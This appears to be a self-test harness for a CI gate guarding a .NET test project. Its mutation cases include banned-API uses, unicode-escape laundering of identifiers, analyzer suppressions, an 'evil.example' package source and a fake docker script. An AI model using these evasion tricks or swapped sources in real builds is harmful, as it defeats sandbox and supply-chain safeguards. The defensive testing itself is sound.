tsrc("a ModuleInitializer", "A9.cs", "namespace Svc.Tests.Unit;\npublic static class A9 { [System.Runtime.CompilerServices.ModuleInitializer] public static void I() { } }\n", "ModuleInitializer")
tsrc("a test discoverer base type", "B1.cs", "namespace Svc.Tests.Unit;\npublic sealed class B1 : Xunit.Sdk.XunitTestCaseDiscoverer { }\n", "Xunit.Sdk")
tsrc("a case orderer", "B2.cs", "namespace Svc.Tests.Unit;\npublic sealed class B2 : ITestCaseOrderer { }\n", "derives from or implements ITestCaseOrderer")
tsrc("a DataAttribute", "B3.cs", "namespace Svc.Tests.Unit;\npublic sealed class B3 : DataAttribute { }\n", "derives from or implements DataAttribute")
tsrc("an IXunitSerializable", "B4.cs", "namespace Svc.Tests.Unit;\npublic sealed class B4 : IXunitSerializable { }\n", "derives from or implements IXunitSerializable")
tsrc("dynamic", "C1.cs", "namespace Svc.Tests.Unit;\npublic static class C1 { public static void M(dynamic d) { } }\n", "`dynamic` is refused")
tsrc("Activator", "C2.cs", "namespace Svc.Tests.Unit;\npublic static class C2 { public static object M() => Activator.CreateInstance(null!)!; }\n", "`Activator` is refused")
tsrc("Environment.Exit", "C3.cs", "namespace Svc.Tests.Unit;\npublic static class C3 { public static void M() { Environment.Exit(0); } }\n", "`Environment` is refused")
tsrc("Process", "C4.cs", "namespace Svc.Tests.Unit;\npublic static class C4 { public static void M() { System.Diagnostics.Process.Start(\"x\"); } }\n", "System namespace/type a test may not name")
tsrc("File.WriteAllText", "C5.cs", "namespace Svc.Tests.Unit;\npublic static class C5 { public static void M() { File.WriteAllText(\"a\", \"b\"); } }\n", "`File` is refused")
tsrc("typeof", "C6.cs", "namespace Svc.Tests.Unit;\npublic static class C6 { public static object M() => typeof(C6); }\n", "`typeof` is refused")
tsrc("GetType()", "C7.cs", "namespace Svc.Tests.Unit;\npublic static class C7 { public static object M(object o) => o.GetType(); }\n", "is refused")
tsrc("a /proc literal", "C8.cs", "namespace Svc.Tests.Unit;\npublic static class C8 { public const string P = \"/proc/self/fd/3\"; }\n", "process-filesystem, temp or gate path")
tsrc("a gates/ literal", "C9.cs", "namespace Svc.Tests.Unit;\npublic static class C9 { public const string P = \"gates/in-dotnet.sh\"; }\n", "process-filesystem, temp or gate path")
tsrc("a Microsoft namespace off the list", "D1.cs", "using Microsoft.Extensions.Hosting;\nnamespace Svc.Tests.Unit;\npublic static class D1 { }\n", "using Microsoft.Extensions.Hosting")
tsrc("an Interop type", "D2.cs", "namespace Svc.Tests.Unit;\npublic static class D2 { public static object M() => System.Runtime.InteropServices.Marshal.AllocHGlobal(1); }\n", "System namespace/type a test may not name")
addfile(TSRC, "L2 an xunit.runner.json under tests/", T + "tests/Svc.Tests/xunit.runner.json", "{}\n", "runner/props/targets/response file")
addfile(TSRC, "L2 a .runsettings under tests/", T + "tests/Svc.Tests/x.runsettings", "<RunSettings />\n", "runner/props/targets/response file")
addfile(TSRC, "L2 a Directory.Build.props under tests/", T + "tests/Svc.Tests/Directory.Build.props", "<Project />\n", "runner/props/targets/response file")
append(TSRC, "L2 the exempt boundary test still refuses Process", T + "tests/Svc.Tests/Architecture/BoundaryTests.cs", "\nclass ZProc { void M() { System.Diagnostics.Process.Start(\"x\"); } }\n", "System namespace/type a test may not name")
append(TSRC, "L2 the exempt observability test still refuses Environment", T + "tests/Svc.Tests/Http/ObservabilityContractTests.cs", "\nclass ZEnv { void M() { Environment.Exit(1); } }\n", "`Environment` is refused")
green(TSRC, "L3 a clean helper (IDisposable, no ambient access)", TU + "ConfigTests.cs", "\npublic sealed class CleanHelper : IDisposable { public void Dispose() { } }\n")
green("test-types", "L3 LINQ .Skip(n) is not a skip", TU + "ConfigTests.cs", "\npublic static class LinqUser { public static int[] M(int[] a) => [.. a.Skip(1)]; }\n")
case("test-types", "L3 a Skip= property", TU + "ConfigTests.cs", "public class ConfigTests", "[Xunit.Fact(Skip = \"x\")] public class ConfigTests", "mentions Skip")

# ---- layer 1 (spelling), layer 2 (compiled ban list pins) and layer 3 (global usings), the adversarial review's findings -------------
SPELL = "spelling"
CSNS = "namespace Svc.Tests.Unit;\n"
def sp(name, fn, body, msg):
    addfile(SPELL, "M4 " + name, TU + fn, CSNS + body, msg)
def spg(name, fn, body):
    # a clean row: the file is added and the whole `spelling` rule must stay green on it
    if ONLY and ONLY != SPELL:
        return
    rel = TU + fn
    wr(rel, CSNS + body)
    try:
        rc, out = run(SPELL)
        say(rc == 0, "M4 %s -> stays GREEN (spelling)%s" % (name, "" if rc == 0 else " :: " + out.strip()[:200]))
    finally:
        os.remove(os.path.join(M, rel))
# the reviewer's laundering fixture, spelled with unicode escapes in identifiers and keywords (hermetic: layer 1 only reads text)
LAUNDER_ESC = (r'''using Xunit.\u0053dk;
using Xunit.Abstractions;
[\u0061ssembly: Xunit.TestFramework("Svc.Tests.Unit.LaunderingFramework", "Svc.Tests")]
public sealed class LaunderingFramework : XunitTestFramework { public LaunderingFramework(IMessageSink s) : base(s) { } }
''')
addfile(SPELL, "M4 the escaped laundering fixture (using Xunit.\\u0053dk, [\\u0061ssembly: TestFramework], XunitTestFramework)", TU + "Laundering.cs", LAUNDER_ESC, "backslash outside a string")
sp("escaped identifier in a using", "E1.cs", r"public static class E1 { public static void M() { Xunit.\u0041ssert.True(true); } }" + "\n", "backslash outside a string")
sp("escaped keyword", "E2.cs", r"p\u0075blic static class E2 { }" + "\n", "backslash outside a string")
sp("long unicode escape (\\U) in an identifier", "E3.cs", r"public static class E\U00000033 { }" + "\n", "backslash outside a string")
sp("an escape in an interpolation hole", "E4.cs", r'public static class E4 { public static string M(int x) => $"{x.T\u006fString()}"; }' + "\n", "backslash outside a string")
sp("verbatim identifier @class", "E5.cs", "public static class E5 { public static int M(int @class) => @class; }\n", "`@` outside a string")
sp("verbatim identifier of a banned name", "E6.cs", "public static class E6 { public static void M() { @System.@IO.File.Exists(\"a\"); } }\n", "`@` outside a string")
sp("a Cyrillic letter in an identifier", "E7.cs", "public static class E7 { public static int M(int \u0430) => \u0430; }\n", "non-ASCII character")
sp("a non-ASCII identifier in a type name", "E8.cs", "public static class E8\u00e9 { }\n", "non-ASCII character")
spg("an escape inside a regular string", "G1.cs", r'public static class G1 { public const string S = "A\u0041\U00000041\x41\n"; }' + "\n")
spg("an escape inside a char literal", "G2.cs", r'''public static class G2 { public const char C = '\u0041'; public const char Q = '\''; public const char D = '\"'; public const char B = '\\'; public const char Dq = '"'; }
''')
spg("a verbatim string with backslashes and doubled quotes", "G3.cs", 'public static class G3 { public const string S = @"c:\\u0041 ""q"" \\"; public const string T = @"\\u0041"; }\n')
spg("a raw string literal with escapes", "G4.cs", 'public static class G4 { public const string S = """\n  a\\u0041 "q" @x \u00e9\n  """; public const string T = """"x """ y\\u0041 """"; }\n')
spg("an interpolated string with escapes around the hole", "G5.cs", r'public static class G5 { public static string M(int x) => $"\u0041{x}\u0041{{}}" + $@"\u0041{x}" + @$"{x}\u0041"; }' + "\n")
spg("a literal inside an interpolation hole", "G6.cs", r'public static class G6 { public static string M(int x) => $"{x}{"\u0041"}{(x > 0 ? "\u0041" : "b")}"; }' + "\n")
spg("a comment that contains an escape, an @ and a non-ASCII letter", "G7.cs", "// \\u0041 @class caf\u00e9 \\U00000041\n/* block \\u0041 @x \u00e9 */\npublic static class G7 { /// <summary>\\u0041 @ \u00e9</summary>\n public static int M() => 1; }\n")
spg("non-ASCII and @ inside literals", "G8.cs", 'public static class G8 { public const string S = "caf\u00e9 \u0430 @class user@example.com"; public const char C = \'\u00e9\'; }\n')
spg("an email-like @ and escapes after a literal ends on the same line", "G9.cs", r'public static class G9 { public const string A = "x"; public const string B = "\u0041"; public const char C = (char)0x41; }' + "\n")
spg("#region text is a comment", "G10.cs", "#region caf\u00e9 \\u0041 @x\npublic static class G10 { }\n#endregion\n")
# layer 3: global usings (the csproj <Using> items and `global using` in a test source)
case("project-props", "M4 a global <Using> of System.Reflection in the test project", T + "tests/Svc.Tests/Svc.Tests.csproj", '<Using Include="Xunit" />', '<Using Include="Xunit" /><Using Include="System.Reflection" />', "global using outside the allowlist")
case("project-props", "M4 a global <Using> of Xunit.Sdk in the test project", T + "tests/Svc.Tests/Svc.Tests.csproj", '<Using Include="Xunit" />', '<Using Include="Xunit.Sdk" />', "global using outside the allowlist")
case("project-props", "M4 a global <Using> list (semicolons) hiding one namespace", T + "tests/Svc.Tests/Svc.Tests.csproj", '<Using Include="Xunit" />', '<Using Include="Xunit;System.IO" />', "global using outside the allowlist")
case("project-props", "M4 a <Using Alias=...> in the test project", T + "tests/Svc.Tests/Svc.Tests.csproj", '<Using Include="Xunit" />', '<Using Include="Xunit" Alias="X" />', "carries attributes outside the allowlist")
case("project-props", "M4 AdditionalFiles in a csproj (a second ban list or a swapped one)", T + "tests/Svc.Tests/Svc.Tests.csproj", "</Project>", '<ItemGroup><AdditionalFiles Include="x.txt" /></ItemGroup></Project>', "item AdditionalFiles is outside the allowlist")
case("project-props", "M4 an AdditionalFileItemNames property", T + "tests/Svc.Tests/Svc.Tests.csproj", "</Project>", "<PropertyGroup><AdditionalFileItemNames>x</AdditionalFileItemNames></PropertyGroup></Project>", "property AdditionalFileItemNames is outside the allowlist")
tsrc("a `global using` of an allowed namespace", "M1.cs", "global using System.Text;\nnamespace Svc.Tests.Unit;\npublic static class M1 { }\n", "`global using` is refused")
tsrc("a `global using` of a banned namespace", "M2.cs", "global using System.Reflection;\nnamespace Svc.Tests.Unit;\npublic static class M2 { }\n", "`global using` is refused")
# layer 2: the compiled ban list, its editorconfig severity and its wiring cannot move
case("pins", "M4 the test ban list emptied", T + "tests/BannedSymbols.Tests.txt", "T:System.IO.File;", "//T:System.IO.File;", "tests/BannedSymbols.Tests.txt is pinned infrastructure")
case("pins", "M4 the test ban list loses Xunit.Sdk", T + "tests/BannedSymbols.Tests.txt", "N:Xunit.Sdk;", "//N:Xunit.Sdk;", "tests/BannedSymbols.Tests.txt is pinned infrastructure")
case("pins", "M4 RS0030 downgraded in tests/.editorconfig", T + "tests/.editorconfig", "dotnet_diagnostic.RS0030.severity = error", "dotnet_diagnostic.RS0030.severity = warning", "tests/.editorconfig is pinned infrastructure")
case("pins", "M4 a second per-file RS0030 opt-in section in tests/.editorconfig", T + "tests/.editorconfig", "[Svc.Tests/Support/UnitFiles.cs]", "[Svc.Tests/Unit/*.cs]", "tests/.editorconfig is pinned infrastructure")
case("pins", "M4 the AdditionalFiles wiring removed from Directory.Build.targets", T + "Directory.Build.targets", "'$(IsTestProject)' == 'true'", "'$(IsTestProject)' == 'never'", "Directory.Build.targets is pinned infrastructure")
case("pins", "M4 the pinned helper edited", T + "tests/Svc.Tests/Support/UnitFiles.cs", "public static string ReadObservability", "public static string ReadAnything", "UnitFiles.cs is pinned infrastructure")
case("pins", "M4 the helper's read-only mount missing from in-dotnet.sh", T + "gates/in-dotnet.sh", "tests/BannedSymbols.Tests.txt", "tests/BannedSymbols.NoTests.txt", "gates/in-dotnet.sh is pinned infrastructure")
addfile("files", "M4 a second ban list under tests/ (a contributor-owned one)", T + "tests/BannedSymbols.Evil.txt", "// nothing\n", "outside the pinned build-file set")
addfile("files", "M4 a .globalconfig under tests/", T + "tests/Svc.Tests/.globalconfig", "is_global = true\ndotnet_diagnostic.RS0030.severity = none\n", "outside the pinned build-file set")
addfile("files", "M4 an .editorconfig beside the test sources", T + "tests/Svc.Tests/Unit/.editorconfig", "[*.cs]\ndotnet_diagnostic.RS0030.severity = none\n", "outside the pinned build-file set")
append("suppressions", "M4 #pragma warning disable RS0030 in a test", T + "tests/Svc.Tests/Unit/ConfigTests.cs", "\n#pragma warning disable RS0030\n", "#pragma warning disable RS0030 is not allowlisted")
append("suppressions", "M4 SuppressMessage of RS0030 in a test", T + "tests/Svc.Tests/Unit/ConfigTests.cs", "\n[System.Diagnostics.CodeAnalysis.SuppressMessage(\"ApiDesign\", \"RS0030\")]\npublic sealed class Z { }\n", "SuppressMessage")
case("suppressions", "M4 NoWarn RS0030 in the test csproj", T + "tests/Svc.Tests/Svc.Tests.csproj", "</Project>", "<PropertyGroup><NoWarn>RS0030</NoWarn></PropertyGroup></Project>", "sets NoWarn")
tsrc("a non-exempt test naming File (the helper is the only way)", "M3.cs", CSNS + "public static class M3 { public static bool M() => File.Exists(\"a\"); }\n", "`File` is refused")
addfile(TSRC, "M4 a copy of the helper under another path is still refused", TU + "UnitFiles.cs", "using System.IO;\nnamespace Svc.Tests.Unit;\npublic static class UnitFiles { public static bool M() => File.Exists(\"a\"); }\n", "`using System.IO` is not on the allowlist")

# ---- text-layer hardening (the reviewer's warnings): namespaces, primary constructors, <Using> identifiers, $$ raw strings
tsrc("a nested namespace Xunit { namespace Sdk }", "N1.cs", "namespace Xunit { namespace Sdk { public sealed class N1 { } } }\n", "`namespace Xunit` is refused")
tsrc("a block namespace outside the test project's own", "N2.cs", "namespace Other.Place { public sealed class N2 { } }\n", "`namespace Other.Place` is refused")
tsrc("a file-scoped namespace outside the test project's own", "N3.cs", "namespace Xunit.Sdk;\npublic sealed class N3 { }\n", "`namespace Xunit.Sdk` is refused")
addfile(TSRC, "M4 a primary constructor with nested parentheses hides a base type", TU + "N4.cs", CSNS + "public sealed class N4(int a = (1)) : Xunit.Sdk.XunitTestCaseDiscoverer { }\n", "Xunit.Sdk")
addfile(TSRC, "M4 a primary constructor with nested parentheses hides a disallowed base type", TU + "N5.cs", CSNS + "public sealed class N5(int a = (1)) : DataAttribute { }\n", "derives from or implements DataAttribute")
addfile("test-types", "M4 a primary constructor with nested parentheses hides a Fact-derived attribute", TU + "N6.cs", CSNS + "public sealed class N6(int a = (1)) : FactAttribute { }\n", "derived from an xunit attribute type")
green(TSRC, "M4 a clean primary constructor with nested parentheses and an allowed base", TU + "ConfigTests.cs", "\npublic sealed class N7(int a = (1)) : IDisposable { public int A => a; public void Dispose() { } }\n")
green(TSRC, "M4 a block namespace inside the test project's own", TU + "ConfigTests.cs", "\nnamespace Svc.Tests.Unit.Inner { public sealed class N8 { } }\n")
case("project-props", "M4 <Using> token that is not an identifier", T + "tests/Svc.Tests/Svc.Tests.csproj", '<Using Include="Xunit" />', '<Using Include="Xunit/../System.IO" />', "not a plain namespace identifier")
case("project-props", "M4 <Using> of a Svc. namespace the unit does not declare", T + "tests/Svc.Tests/Svc.Tests.csproj", '<Using Include="Xunit" />', '<Using Include="Svc.Evil" />', "global using outside the allowlist")
tsrc("a block comment between `namespace` and Xunit", "N9.cs", "namespace/**/Xunit;\npublic sealed class N9 { }\n", "`namespace Xunit` is refused")
_nsx = T + "src/Svc.Core/NsX.cs"
if not ONLY or ONLY == "project-props":
    wr(_nsx, "namespace Xunit.Sdk;\npublic static class NsX { }\n")
    try:
        case("project-props", "M4 <Using> of Xunit.Sdk declared under src (not Svc.*)", T + "tests/Svc.Tests/Svc.Tests.csproj", '<Using Include="Xunit" />', '<Using Include="Xunit.Sdk" />', "global using outside the allowlist")
    finally:
        os.remove(os.path.join(M, _nsx))
case("project-props", "M4 <Using> of a namespace the unit's src declares stays allowed", T + "tests/Svc.Tests/Svc.Tests.csproj", '<Using Include="Xunit" />', '<Using Include="Xunit" /><Using Include="Svc.Core" /><Using Include="System.Reflection" />', "System.Reflection")
sp("a $$ raw interpolated string", "R1.cs", 'public static class R1 { public static string M(int x) => $$"""{{x}} \\u0041""" ; }\n', "raw interpolated string")
spg("a plain $ and a raw string stay green", "R2.cs", 'public static class R2 { public static string M(int x) => $"{x}" + """a""" + "$$ cost"; }\n')

def wf_cases():
    if ONLY and ONLY != "workflow-base-check":
        return
    W = T + ".github/workflows/dotnet-unit.yml"
    rc, out = run("workflow-base-check")
    say(rc == 0, "W1 the shipped workflow runs the base ref's copy of base-check.sh" + ("" if rc == 0 else " :: " + out.strip()[:160]))
    case("workflow-base-check", "W1 the head copy runs unconditionally (a PR editing it grades itself)", W, 'else echo "::notice::the base ref has no gates/base-check.sh (a first introduction or a new unit): the head copy runs"; bash gates/base-check.sh "origin/${BASE_REF}"; fi', 'fi; bash gates/base-check.sh "origin/${BASE_REF}"', "head copy of gates/base-check.sh may run only")
    case("workflow-base-check", "W1 the base copy is not taken from the base ref", W, 'git show "origin/${BASE_REF}:${p}gates/base-check.sh" > "$RUNNER_TEMP/base-check.sh"', 'cp gates/base-check.sh "$RUNNER_TEMP/base-check.sh"', "BASE ref's copy")
    case("workflow-base-check", "W1 the base copy does not judge the unit in the tree", W, 'BASE_CHECK_UNIT="$PWD" bash', 'bash', "BASE ref's copy")
wf_cases()

def wf_schedule_cases():
    if ONLY and ONLY != "workflow-schedule":
        return
    W = T + ".github/workflows/dotnet-unit.yml"
    rc, out = run("workflow-schedule")
    say(rc == 0, "S1 the shipped workflow defines no schedule (the honest variant is green)" + ("" if rc == 0 else " :: " + out.strip()[:160]))
    anchor = "  workflow_call:\n    inputs:"
    say(rd(W).count(anchor) == 1, "S1 the schedule mutation anchor occurs exactly once in the workflow (the insertion applies exactly once)")
    case("workflow-schedule", "S1 a schedule trigger is inserted", W, anchor, '  schedule:\n    - cron: "1 2 * * *"\n' + anchor, "defines a schedule")
    case("workflow-schedule", "S1 a bare cron key is inserted", W, anchor, anchor + '\n      cron: "1 2 * * *"', "defines a schedule")
wf_schedule_cases()

def console_cases():
    if ONLY and ONLY != "results":
        return
    names = SRC_TESTS; n = len(names)
    def go(name, line, msg):
        wr("res.trx", trx(names)); wr("console.txt", ("noise\n" + line + "\n") if line else "noise\n")
        rc, out = run("results", M + "/res.trx", M + "/console.txt")
        hit = [l for l in out.split("\n") if l.startswith("FAIL results:") and (msg or "") in l]
        say((rc == 0) if msg is None else (rc != 0 and bool(hit)), "R3 %s -> %s%s" % (name, "GREEN" if msg is None else "RED (" + msg + ")", "" if ((rc == 0) if msg is None else (rc != 0 and bool(hit))) else " :: " + out.strip()[:200]))
        if msg is not None and ((rc == 0) if msg is None else (rc != 0 and bool(hit))): print("MUTATION-RED: R3 " + name)
        os.remove(M + "/res.trx"); os.remove(M + "/console.txt")
    go("console and report agree", "Passed!  - Failed:     0, Passed:    %d, Skipped:     0, Total:    %d, Duration: 3 s" % (n, n), None)
    go("console says fewer tests ran than the report lists", "Passed!  - Failed:     0, Passed:    %d, Skipped:     0, Total:    %d, Duration: 3 s" % (n - 1, n - 1), "disagrees")
    go("console says skipped", "Passed!  - Failed:     0, Passed:    %d, Skipped:     2, Total:    %d, Duration: 3 s" % (n - 2, n), "disagrees")
    go("console says failed", "Failed!  - Failed:     1, Passed:    %d, Skipped:     0, Total:    %d, Duration: 3 s" % (n - 1, n), "disagrees")
    go("console holds no summary", "", "no `Passed!")
console_cases()

def bom_case():
    if ONLY and ONLY != "ancestors":
        return
    base = M + "/ancb"
    shutil.rmtree(base, ignore_errors=True)
    os.makedirs(base + "/services"); os.mkdir(base + "/.git")
    shutil.copytree(M + "/template", base + "/services/u")
    try:
        with open(base + "/.editorconfig", "wb") as f:
            f.write(b"\xef\xbb\xbfroot = true\n[*]\nindent_size = 2\n")
        rc, out = bash(CHECK, "--only", "ancestors", base + "/services/u")
        say(rc == 0, "F1 a root .editorconfig with a UTF-8 BOM before `root = true` is tolerated" + ("" if rc == 0 else " :: " + out.strip()[:160]))
        with open(base + "/.editorconfig", "wb") as f:
            f.write(b"\xef\xbb\xbf[*]\nroot = true\n")
        rc, out = bash(CHECK, "--only", "ancestors", base + "/services/u")
        say(rc == 1 and "convention file above the unit" in out, "F1 a BOM file whose first directive is not `root = true` is still RED")
        if rc == 1 and "convention file above the unit" in out: print("MUTATION-RED: F1 BOM editorconfig")
    finally:
        shutil.rmtree(base, ignore_errors=True)
bom_case()

def ro_cases():
    if ONLY and ONLY != "ro-mounts":
        return
    env = dict(os.environ, IN_DOTNET_DRY="1")
    p = subprocess.run(["bash", M + "/template/gates/in-dotnet.sh", "true"], capture_output=True, text=True, env=env)
    out = p.stdout
    need = ["/work/gates:ro", "/work/Makefile:ro", "/work/unit.mk:ro", "/work/image.lock:ro", "/work/Directory.Build.props:ro", "/work/tests/Svc.Tests/stryker-core.json:ro"]
    miss = [n for n in need if n not in out]
    say(p.returncode == 0 and not miss, "A1 the docker command mounts the gates, Makefile, unit.mk, image.lock, props and stryker configs READ-ONLY over the rw unit mount" + ("" if not miss else " :: missing " + str(miss)))
    say(out.index("/work ") < out.index("/work/gates:ro") if "/work " in out and "/work/gates:ro" in out else False, "A1 the read-only mounts come AFTER the unit mount (docker applies them in order)")
    p2 = subprocess.run(["bash", M + "/template/gates/in-dotnet.sh", "true"], capture_output=True, text=True, env=dict(env, IN_DOTNET_RO_BUILD="1"))
    need2 = ["/work/src:ro"]
    say(p2.returncode == 0 and all(n in p2.stdout for n in need2) and "/work/src:ro" not in out, "A2 the test lanes (IN_DOTNET_RO_BUILD=1) mount src/ read-only, the other lanes do not")
    # a path of the pinned list that is not mounted read-only is a finding: every PIN_FILES entry except the script that is run by the host must be covered
    pins = [f for f in NS["PIN_FILES"] if f != ".github/workflows/dotnet-unit.yml"]
    unc = [f for f in pins if "/work/" + f + ":ro" not in out and not any(("/work/" + f).startswith(m.split(":")[0].rstrip("/") + "/") for m in re.findall(r"/work/\S+?:ro", out))]
    say(not unc, "A1 every pinned infrastructure file is under a read-only mount" + ("" if not unc else " :: not covered " + str(unc)))
ro_cases()

def git(repo, *a):
    subprocess.run(["git", "-C", repo, "-c", "user.email=t@t", "-c", "user.name=t", "-c", "commit.gpgsign=false", *a], check=True, capture_output=True)

def basecheck(name, mutate, ok, msg, no_base=False):
    if ONLY and ONLY != "base-check":
        return
    repo = M + "/bc"
    shutil.rmtree(repo, ignore_errors=True)
    os.makedirs(repo + "/gates")
    for g in ("unit-check.sh", "base-check.sh"):
        shutil.copy(M + "/template/gates/" + g, repo + "/gates/" + g)
    subprocess.run(["git", "init", "-q", repo], check=True)
    if no_base:
        os.remove(repo + "/gates/unit-check.sh")
    git(repo, "add", "-A"); git(repo, "commit", "-qm", "base")
    shutil.copy(M + "/template/gates/unit-check.sh", repo + "/gates/unit-check.sh")
    uc = repo + "/gates/unit-check.sh"
    mutate(uc)
    with open(repo + "/note.txt", "w") as f:
        f.write("head\n")
    git(repo, "add", "-A"); git(repo, "commit", "-qm", "head")
    rc, out = bash(repo + "/gates/base-check.sh", "HEAD~1", "")
    good = (rc == 0 and "base-check: ok" in out) if ok else (rc == 1 and msg in out)
    say(good, "E1 base-check: %s -> %s%s" % (name, "ok" if ok else "RED (%s)" % msg, "" if good else " :: " + out.strip()[:240]))
    if not ok and (good): print("MUTATION-RED: E1 base-check " + name)
    shutil.rmtree(repo, ignore_errors=True)

def edit_file(fn):
    def m(p):
        t = open(p, encoding="utf-8").read(); t2 = fn(t); assert t2 != t, "mutation not applied"
        open(p, "w", encoding="utf-8").write(t2)
    return m
basecheck("an unchanged unit", lambda p: None, True, "")
basecheck("a new unit (no base copy)", lambda p: None, True, "", no_base=True)
basecheck("a pin digest moved", edit_file(lambda t: re.sub(r'("Makefile": ")[0-9a-f]{64}', lambda m: m.group(1) + "0" * 64, t, 1)), False, "pinned infrastructure moved")
basecheck("code changed outside the table", edit_file(lambda t: t + "\n# loosened\n"), False, "differs from the base outside the pin table")
basecheck("a rule weakened", edit_file(lambda t: t.replace('fail("pins", "%s is pinned infrastructure and is missing" % f)', "pass", 1)), False, "differs from the base outside the pin table")
basecheck("the origin table changed", edit_file(lambda t: t.replace("https://api.nuget.org/v3/index.json", "https://evil.example/v3/index.json", 1)), False, "differs from the base outside the pin table")
basecheck("a fake second pin table carrying code", edit_file(lambda t: t.replace("# BEGIN PINS", "# BEGIN PINS\nimport os; os.system('true')\n# END PINS\n# BEGIN PINS", 1)), False, "appear exactly once")
basecheck("the marker text in a comment elsewhere", edit_file(lambda t: t + "\n# see BEGIN PINS\n"), False, "appear exactly once")
basecheck("a row that breaks the strict grammar", edit_file(lambda t: t.replace('    "Makefile": "', '    "Makefile" : "', 1)), False, "strict row grammar")
basecheck("a pinned file added to the set", edit_file(lambda t: t.replace("\n}\n# END " + "PINS", '\n    "extra.sh": "' + "a" * 64 + '",\n}\n# END ' + "PINS", 1)), False, "pinned file set changed")
basecheck("a pinned file removed from the set", edit_file(lambda t: re.sub(r'    "unit.mk": "[0-9a-f]{64}",\n', "", t, 1)), False, "pinned file set changed")

# ---- the wrapper removes only the container THIS run created -----------------------------------------------------------------------------
# By the id `docker run --cidfile` wrote (only after a successful create), never by name: a timeout or a signal above the wrapper kills only
# the docker CLIENT, and a name may belong to someone else's container. The cidfile is in a private `mktemp -d` that no -v mounts and its
# content must be exactly one 64-hex line. A fake `docker` on PATH records its calls (see cleanup_cases); each mutant of the wrapper must go
# RED in the behaviour cases, and the static rule `container-cleanup` must go RED on the wrapper text.
CC_HARNESS = r'''
# cleanup-cases <work> <unit> <label> [groups]: behaviour of one container wrapper (gates/<label>.sh in the copy <unit>) against a fake `docker`
# on PATH. The fake records every call, honours --cidfile (writes a 64-hex id only after a successful create; refuses an existing file; `rm -f`
# kills the fake "container"), and can simulate a name conflict (FAKE_CONFLICT), a hang (FAKE_SLEEP), a foreign id written into every mounted
# path (FAKE_FOREIGN=<id>), a corrupt cidfile (FAKE_CIDCONTENT=garbage|two), a failing build (FAKE_BUILDFAIL), an existing image tag
# (FAKE_TAG_EXISTS), a build that takes FAKE_BUILD_SLEEP seconds and leaves a labelled partial image the moment it starts, a run that records the signals it receives (FAKE_SIGLOG) or ignores TERM (FAKE_IGNORE_TERM), and the run's exit code
# (FAKE_RC). [groups] = space-separated subset of: a b c d e g img build sig second stdin ign guard (default: all). Prints `ok <msg>` / `FAIL <msg>`.
cleanup_cases() {
  local work="$1" unit="$2" label="$3" groups="${4:-}" fb="$1/fakebin" log="$1/docker.log" created="$1/created" tmpd="$1/tmpd" sig="$1/siglog" pidf="$1/fake.pid"
  mkdir -p "$fb" "$tmpd"
  cat >"$fb/docker" <<'FAKE'
#!/bin/sh
echo "$*" >>"$FAKE_DOCKER_LOG"
cid=""; prev=""
for a in "$@"; do
  [ "$prev" = --cidfile ] && cid="$a"
  if [ "$prev" = -v ] && [ -n "${FAKE_FOREIGN:-}" ]; then
    src="${a%%:*}"
    if [ -d "$src" ]; then
      for f in "$src/cid" "$src/sync.cid" "$src/run.cid"; do [ -e "$f" ] || echo "$FAKE_FOREIGN" >"$f"; done
      find "$src" -name '*cid*' -type f 2>/dev/null | while read -r f; do echo "$FAKE_FOREIGN" >"$f"; done
    fi
  fi
  prev="$a"
done
if [ "$1" = build ]; then
  [ -z "${FAKE_BUILDFAIL:-}" ] || exit 1
  lab=""; iid=""; p=""
  for a in "$@"; do [ "$p" = --label ] && lab="$a"; [ "$p" = --iidfile ] && iid="$a"; p="$a"; done
  img="sha256:$(printf '%064x' "$$")"
  [ -z "$lab" ] || echo "$lab $img" >>"$FAKE_IMGS"   # a build leaves a labelled (partial) image as soon as it starts
  trap 'exit 143' TERM; trap 'exit 130' INT
  n=0; while [ "$n" -lt $((${FAKE_BUILD_SLEEP:-0} * 5)) ]; do sleep 0.2; n=$((n + 1)); done
  [ -z "$iid" ] || printf '%s' "$img" >"$iid"        # the runtime writes it only when the build FINISHED
  exit 0
fi
if [ "$1" = image ] && [ "$2" = ls ]; then          # image ls -q --no-trunc --filter label=KEY=VALUE
  want=""; for a in "$@"; do case "$a" in label=*) want="${a#label=}" ;; esac; done
  [ -z "$want" ] || [ ! -s "$FAKE_IMGS" ] || while read -r l i; do [ "$l" != "$want" ] || echo "$i"; done <"$FAKE_IMGS"
  exit 0
fi
if [ "$1" = image ] && [ "$2" = inspect ]; then [ -n "${FAKE_TAG_EXISTS:-}" ]; exit; fi
if [ "$1" = rm ] && [ -s "$FAKE_PIDFILE" ]; then kill -9 "$(cat "$FAKE_PIDFILE")" 2>/dev/null; exit 0; fi
if [ "$1" = run ]; then
  [ -z "${FAKE_CONFLICT:-}" ] || { echo "name conflict" >&2; exit 125; }
  echo "$$" >"$FAKE_PIDFILE"
  log_sig() { [ -z "${FAKE_SIGLOG:-}" ] || echo "$1" >>"$FAKE_SIGLOG"; }
  if [ -n "${FAKE_IGNORE_TERM:-}" ]; then trap 'log_sig TERM' TERM; else trap 'log_sig TERM; exit 143' TERM; fi
  trap 'log_sig INT; exit 130' INT
  if [ -n "$cid" ]; then
    [ ! -e "$cid" ] || exit 125
    case "${FAKE_CIDCONTENT:-}" in
      garbage) echo "not-a-container-id" >"$cid" ;;
      two) printf '%s\n%s\n' "$(printf '%064x' 1)" "$(printf '%064x' 2)" >"$cid" ;;
      *) id="$(printf '%048x%016x' 0 "$$")"; echo "$id" >"$cid"; echo "$id" >"$FAKE_CREATED" ;;
    esac
  fi
  [ -z "${FAKE_STDIN:-}" ] || cat >"$FAKE_STDIN"
  if [ "${FAKE_SLEEP:-0}" != 0 ]; then
    n=0; while [ "$n" -lt $((FAKE_SLEEP * 5)) ]; do sleep 0.2; n=$((n + 1)); done
  fi
  case " $* " in *" --entrypoint "*) echo 1000 ;; esac
  exit "${FAKE_RC:-0}"
fi
exit 0
FAKE
  chmod +x "$fb/docker"
  export FAKE_IMGS="$work/imgs"
  local foreign=eeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeeee id64='^rm -f [0-9a-f]{64}$' rc o
  local -a extra=()
  case "$label" in in-ruby) extra=(IN_RUBY_TIMEOUT=120) ;; esac   # a hang guard only: a 1 s wrapper kill made every slow case read as a timeout under load
  want() { [ -z "$groups" ] && return 0; case " $groups " in *" $1 "*) return 0 ;; esac; return 1; }
  go() { # <env...>: run the wrapper once under a load-proof 30 s wall budget (a hang guard, never a speed check), against the fake; sets rc. A 124 is a SELFTEST BUG
